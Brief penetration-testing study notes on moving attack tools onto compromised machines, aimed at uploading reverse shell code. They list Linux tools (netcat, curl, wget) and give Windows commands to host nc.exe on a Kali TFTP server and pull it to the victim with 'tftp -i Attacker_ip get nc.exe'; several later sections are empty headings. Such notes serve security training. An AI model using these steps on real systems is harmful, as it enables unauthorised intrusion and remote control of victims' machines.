## 1. Goals
* To use legitimate administrative tools
* To upload reverse shell code to victim 

## 2. Linux victims
* To use pre-installed netcat, curl or wget

## 3. Windows victims
### 3.1 Use TFTP to transfer files 
* Pre-installed: Up to WinXP, 2003 
* UDP port 69.
* Need to install: Win7 and 2008 and above

In attacker, to install TFTP server in Kali
* mkdir /tftp
* atftpd --daemon --port 69 /tftp
* cp /usr/share/windows-binaries/nc.exe /tftp/

In victim, to get files from attacker 
* tftp -i Attacker_ip get nc.exe

### 3.2 Use FTP to transfer files 

### 3.3 Use VBScript to transfer files

### 3.4 Use PowerShell to transfer files

### 3.5 Use debug.exe to transfer files
